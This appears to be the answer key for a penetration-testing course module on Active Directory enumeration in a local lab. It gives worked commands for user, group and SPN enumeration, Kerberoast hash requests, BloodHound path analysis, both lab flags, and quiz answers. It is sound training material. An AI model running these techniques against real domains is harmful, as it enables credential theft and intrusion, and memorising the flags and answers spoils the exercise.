# Answers: Active Directory enumeration — worked solutions and quiz

Course: PEN-200 (Penetration Testing with Kali Linux) · Module 17 · Level 200 (OSCP)

Worked solutions for every lab exercise, then a self-check quiz. All commands are run from **Kali**
against the **Option A** Samba-AD container (`dc01.corp.local` → `127.0.0.1`), using the handed
foothold `CORP\stephanie` / `Summer2024!`. The two flags are:

- **`PEN200-M17-DESC{d3scr1pt10n_f13lds_l34k_s3cr3ts}`** — in a user `description` attribute.
- **`PEN200-M17-SHARE{ld4p_t0_smb_l00t_2024}`** — on the `corp-data` SMB share.

Outputs are representative; exact ordering, SIDs, and timestamps vary per build.

---

## Exercise 1 — Stand up the lab and confirm the foothold

```bash
docker compose up -d --build
docker compose ps                 # corp-dc01 ... Up
echo "127.0.0.1 dc01.corp.local corp.local CORP" | sudo tee -a /etc/hosts

netexec smb dc01.corp.local -u stephanie -p 'Summer2024!'
#   SMB  127.0.0.1  445  DC01  [*] Windows ... (name:DC01) (domain:corp.local) (signing:True)
#   SMB  127.0.0.1  445  DC01  [+] corp.local\stephanie:Summer2024!

smbclient -L //dc01.corp.local/ -U 'CORP\stephanie%Summer2024!'
#   Sharename       Type      Comment
#   ---------       ----      -------
#   sysvol          Disk
#   netlogon        Disk
#   corp-data       Disk
#   IPC$            IPC
```

**Reasoning.** The `[+]` from NetExec confirms valid domain credentials and shows the domain
(`corp.local`) and DC name (`DC01`). The share list confirms the two default DC shares (`sysvol`,
`netlogon`) plus a **non-default `corp-data`** — the first thing worth investigating. Record domain =
`corp.local`, DC = `DC01`, shares = sysvol/netlogon/corp-data.

> **Dead end worth knowing:** connecting by `127.0.0.1` instead of the name forces NTLM and is fine
> for SMB/LDAP, but Kerberos operations (Exercise 4) need the *name* `dc01.corp.local` to resolve and
> the clock to be within ~5 min of the DC. That is why we added the `/etc/hosts` line.

---

## Exercise 2 — Enumerate domain users and groups

**Method 1 — LDAP (`ldapsearch`):**

```bash
BASE='DC=corp,DC=local'
BIND='stephanie@corp.local'; PW='Summer2024!'; DC=dc01.corp.local

# users
ldapsearch -x -LLL -H ldap://$DC -D "$BIND" -w "$PW" -b "$BASE" \
  '(objectClass=user)' sAMAccountName | grep -i sAMAccountName
#   sAMAccountName: Administrator
#   sAMAccountName: stephanie
#   sAMAccountName: dave
#   sAMAccountName: maria
#   sAMAccountName: backup_svc
#   sAMAccountName: svc-web
#   (plus machine/krbtgt accounts)

# groups
ldapsearch -x -LLL -H ldap://$DC -D "$BIND" -w "$PW" -b "$BASE" \
  '(objectClass=group)' sAMAccountName | grep -i sAMAccountName
#   ... Domain Admins, Enterprise Admins, Domain Users, IT Support, Tier1 Admins ...
```

**Method 2 — RPC (`rpcclient`):**

```bash
rpcclient -U 'CORP\stephanie%Summer2024!' dc01.corp.local -c 'enumdomusers'
#   user:[Administrator] rid:[0x1f4]
#   user:[stephanie]     rid:[...]
#   user:[backup_svc]    rid:[...]
#   user:[svc-web]       rid:[...]  ...
rpcclient -U 'CORP\stephanie%Summer2024!' dc01.corp.local -c 'enumdomgroups'
```

**Who is Domain Admin (direct members):**

```bash
ldapsearch -x -LLL -H ldap://$DC -D "$BIND" -w "$PW" -b "$BASE" \
  '(sAMAccountName=Domain Admins)' member
#   member: CN=Administrator,CN=Users,DC=corp,DC=local
#   member: CN=Tier1 Admins,CN=Users,DC=corp,DC=local        <-- a GROUP is a member!
```

**Password / lockout policy:**

```bash
netexec smb dc01.corp.local -u stephanie -p 'Summer2024!' --pass-pol
#   Account Lockout Threshold: None   (or a number) ; Minimum pw length: 7 ; etc.
```

**Reasoning.** Two independent methods agree on five interesting accounts. The key observation is that
`Domain Admins` has a **group** (`Tier1 Admins`) as a direct member — direct enumeration already hints
at nesting, which Exercise 5 confirms end to end. Note the lockout threshold before any Module 18
spraying.

---

## Exercise 3 — Harvest secrets from attributes and shares

**The description flag** — dump the `description` attribute on every user. `rpcclient querydispinfo`
is the fastest one-shot; `ldapsearch` is the precise one.

```bash
rpcclient -U 'CORP\stephanie%Summer2024!' dc01.corp.local -c 'querydispinfo'
#   ... Account: svc-web  Name: ...  Desc: PEN200-M17-DESC{d3scr1pt10n_f13lds_l34k_s3cr3ts}

# or, targeted:
ldapsearch -x -LLL -H ldap://dc01.corp.local -D 'stephanie@corp.local' -w 'Summer2024!' \
  -b 'DC=corp,DC=local' '(description=*)' sAMAccountName description
#   sAMAccountName: svc-web
#   description: PEN200-M17-DESC{d3scr1pt10n_f13lds_l34k_s3cr3ts}
```

> **Flag (description):** `PEN200-M17-DESC{d3scr1pt10n_f13lds_l34k_s3cr3ts}` — from the `svc-web`
> user's `description` attribute.

**The share flag** — read `corp-data`:

```bash
smbclient //dc01.corp.local/corp-data -U 'CORP\stephanie%Summer2024!'
#   smb: \> ls
#   flag.txt            A   ...
#   IT-handover.txt     A   ...
#   smb: \> get flag.txt
#   smb: \> get IT-handover.txt
#   smb: \> exit
cat flag.txt
#   PEN200-M17-SHARE{ld4p_t0_smb_l00t_2024}
cat IT-handover.txt
#   ... "svc-web temp password is recorded in the account description until rotation."
#   ... "Remember to flatten the Tier1 Admins nesting before the audit!"
```

> **Flag (share):** `PEN200-M17-SHARE{ld4p_t0_smb_l00t_2024}` — from `//dc01.corp.local/corp-data/flag.txt`.

**Reasoning.** `description`/`info` fields and convenience shares are two of the most reliable
real-world credential leaks. The handover note is deliberate colour: it confirms the description leak
and foreshadows the nesting misconfiguration you will prove in Exercise 5. A faster bulk alternative:
`netexec smb dc01.corp.local -u stephanie -p 'Summer2024!' -M spider_plus` dumps metadata for every
readable file.

---

## Exercise 4 — Enumerate SPNs and service accounts

```bash
# LDAP: accounts with any SPN
ldapsearch -x -LLL -H ldap://dc01.corp.local -D 'stephanie@corp.local' -w 'Summer2024!' \
  -b 'DC=corp,DC=local' '(servicePrincipalName=*)' sAMAccountName servicePrincipalName
#   sAMAccountName: backup_svc
#   servicePrincipalName: MSSQLSvc/dc01.corp.local:1433
#   sAMAccountName: svc-web
#   servicePrincipalName: HTTP/web01.corp.local
#   (DC01$ and krbtgt also carry SPNs — those are machine/system, not user service accounts)

# Impacket: list, and request the roastable hashes as evidence
GetUserSPNs.py corp.local/stephanie:'Summer2024!' -dc-ip 127.0.0.1
GetUserSPNs.py corp.local/stephanie:'Summer2024!' -dc-ip 127.0.0.1 -request -outputfile kroast.out
#   $krb5tgs$23$*backup_svc$CORP.LOCAL$MSSQLSvc/dc01.corp.local:1433*$a1b2...<long>

# or with NetExec
netexec ldap dc01.corp.local -u stephanie -p 'Summer2024!' --kerberoasting kroast.out
head -c 120 kroast.out    # shows the $krb5tgs$ blob
```

**Reasoning.** Filtering on `(servicePrincipalName=*)` isolates the *service* accounts. `backup_svc`
and `svc-web` are the two user service accounts (ignore `DC01$`/`krbtgt`, which are machine/system).
Each is a Kerberoast target because any domain user can request its service ticket, which is encrypted
with the account's password hash — the `$krb5tgs$` blob we just captured. **We stop here**: cracking
`kroast.out` (e.g. with Hashcat mode 13100) and the `backup_svc`→privilege consequence are Module 18.
As evidence, `enum-report.md` records the two SPN strings and shows one `$krb5tgs$` line.

---

## Exercise 5 — Build the graph and find the path to Domain Admins

```bash
mkdir -p bh && cd bh
bloodhound-python -u stephanie -p 'Summer2024!' -d corp.local -ns 127.0.0.1 \
  -c All --zip -o corp
#   INFO: Found 1 domains / Found AD domain: corp.local
#   INFO: Done in 00M 0XS
#   -> corp_<timestamp>_bloodhound.zip

# start Neo4j + BloodHound GUI (CE), then drag the ZIP into the window
sudo neo4j start        # or: sudo systemctl start neo4j
bloodhound              # the GUI; log into Neo4j, Upload Data -> the .zip
```

In the GUI:

1. Search `stephanie@corp.local`, right-click → **Mark User as Owned**.
2. **Analysis → Shortest Paths to Domain Admins** (or set start = `stephanie`, end = `DOMAIN
   ADMINS@CORP.LOCAL`, run *Shortest Path*).
3. Read the path left to right:

```
STEPHANIE@CORP.LOCAL
      │ MemberOf
      ▼
IT SUPPORT@CORP.LOCAL
      │ MemberOf
      ▼
TIER1 ADMINS@CORP.LOCAL
      │ MemberOf
      ▼
DOMAIN ADMINS@CORP.LOCAL
```

**Reasoning.** No single object looks dangerous — `stephanie` is just in "IT Support". But the graph
shows IT Support is nested into Tier1 Admins, which is nested into Domain Admins, so **`stephanie` is
effectively a Domain Admin through transitive group membership.** This is exactly what `net group
"Domain Admins"` (direct members only) hides and what `Get-NetGroupMember -Recurse` or BloodHound
reveals. Confirm non-graphically:

```bash
net rpc group members "Domain Admins" -U 'CORP\stephanie%Summer2024!' -S dc01.corp.local
#   CORP\Administrator
#   CORP\stephanie          <-- resolved recursively through the nested groups
```

> **Note on fidelity:** this path is built from `MemberOf` edges, which `bloodhound-python` collects
> reliably against Samba. SharpHound-only edges (`HasSession`, `AdminTo` from local-group collection,
> LAPS, GPO) require the Option B Windows lab.

---

## Exercise 6 — Enumeration findings summary (capstone)

A model summary to place at the top of `enum-report.md`:

```markdown
# corp.local — enumeration findings (foothold: CORP\stephanie)

Domain/forest: corp.local (NetBIOS CORP) · DC: DC01 (dc01.corp.local)
Account lockout threshold: <value from --pass-pol>   (set spraying/roasting pace accordingly)

1. Users (6 principal accounts): Administrator, stephanie, dave, maria, backup_svc, svc-web.
   Domain Admins — DIRECT: Administrator, Tier1 Admins(group).
   Domain Admins — EFFECTIVE (recursive): Administrator, stephanie  <-- via nesting.

2. Service accounts (Kerberoast targets):
   - backup_svc  SPN MSSQLSvc/dc01.corp.local:1433
   - svc-web     SPN HTTP/web01.corp.local
   Captured one $krb5tgs$ hash as evidence (kroast.out) — not cracked (Module 18).

3. Leaked secrets:
   - description of svc-web -> PEN200-M17-DESC{d3scr1pt10n_f13lds_l34k_s3cr3ts}
   - corp-data share flag   -> PEN200-M17-SHARE{ld4p_t0_smb_l00t_2024}

4. Attack path (BloodHound, stephanie marked Owned):
   stephanie -MemberOf-> IT Support -MemberOf-> Tier1 Admins -MemberOf-> Domain Admins

CONCLUSION: The single most impactful finding is that the foothold user stephanie is an
EFFECTIVE Domain Admin through excessive group nesting (IT Support -> Tier1 Admins ->
Domain Admins) — discovered by BloodHound recursive membership analysis, not visible to a
one-level `net group "Domain Admins"` query.
```

**Reasoning.** The summary is ordered the way a teammate consumes it: scope and policy first, then
*who owns the domain*, then the service accounts and secrets that Module 18 will weaponise, then the
graph path, then a single prioritised conclusion. Every line cites the enumeration step that produced
it, which is what makes it defensible in a report.

---

## Self-check quiz

1. What is the true security boundary in Active Directory — the domain or the forest — and why does it
   matter to an attacker?
2. Which built-in group gives essentially every valid domain account read access to most of the
   directory, and what offensive consequence follows?
3. A user account has a non-empty `servicePrincipalName` attribute. What does that tell you, and which
   Kerberos message type is encrypted with that account's key?
4. `net group "Domain Admins" /domain` shows only `Administrator`, yet BloodHound says your foothold
   user is Domain Admin. How is that possible, and which command/feature reveals it?
5. Name two LDAP/RPC-readable places where cleartext secrets commonly leak to an unprivileged user.
6. Why must you check the account-lockout policy *before* doing authenticated enumeration or password
   work, and which command shows it?
7. Give the Linux equivalents you would use (no Windows box available) for: (a) listing domain users,
   (b) listing SPNs, (c) collecting data for BloodHound.
8. In Kerberos, what is the difference between a TGT and a TGS, and which one is the basis of
   Kerberoasting?
9. The lab's Samba-AD container reproduces LDAP/SMB/Kerberos enumeration well but is missing some
   BloodHound edges. Name one edge type you would *not* expect to see on it, and why.
10. The exercise says "find the path, do not attack it." Which later modules perform the attack, and
    what is the one-line reason enumeration must come first?

### Answers

1. The **forest**. All domains in a forest trust each other transitively, so compromising one domain
   can lead to the whole forest; a domain is only a replication/authentication (Kerberos realm)
   boundary, not a security boundary.
2. **Authenticated Users** (effectively any valid domain account) has read access to most objects and
   attributes. Consequence: a single low-privileged foothold account can enumerate and map the entire
   domain — users, groups, computers, GPOs, trusts, ACLs, SPNs.
3. It is a **service account**; the account's password is usually weak and rarely rotated. The
   **TGS / service ticket** (TGS-REP) is encrypted with that account's key, which is why any user can
   request it and crack it offline (Kerberoasting).
4. Through **nested group membership**: the foothold user is in a group that is (transitively) a member
   of Domain Admins. `net ...` shows only *direct* members; `Get-NetGroupMember -Recurse`, `net rpc
   group members`, or BloodHound's recursive analysis reveal the effective membership.
5. Any two of: user **`description`**/`info` attributes; **SMB shares** (scripts, `web.config`,
   backups, `passwords.xlsx`); **SYSVOL** logon scripts and GPP `cpassword` in `Groups.xml`.
6. Because authenticated binds with wrong/stale creds, spraying, or roasting can **lock accounts** if
   the threshold is low, which is noisy and can break the engagement. Show it with `net accounts
   /domain` (Windows) or `netexec smb <dc> -u u -p p --pass-pol` (Linux).
7. (a) `ldapsearch ... '(objectClass=user)' sAMAccountName` or `rpcclient -c enumdomusers` or `netexec
   smb <dc> --users`; (b) `ldapsearch ... '(servicePrincipalName=*)'` or `GetUserSPNs.py`; (c)
   `bloodhound-python -c All`.
8. The **TGT** (Ticket-Granting Ticket) proves you authenticated and is used to request further
   tickets; a **TGS** (service ticket) grants access to one specific service (SPN). The **TGS** is the
   basis of Kerberoasting because it is encrypted with the service account's password hash.
9. Any of: **`HasSession`** (needs live Windows logon sessions), **`AdminTo`/local-admin** edges (need
   Windows local-group collection), **LAPS**, or **GPO** edges — the Samba DC has no Windows session
   data, local SAM/group collection, LAPS, or GPO processing, so those edges are absent.
10. **Module 18** attacks AD authentication (e.g. Kerberoasting, AS-REP roasting, spraying) and
    **Module 19** does lateral movement. Enumeration must come first because AD compromise is
    path-driven — you cannot choose or chain the right attack until you have mapped who can compromise
    whom.
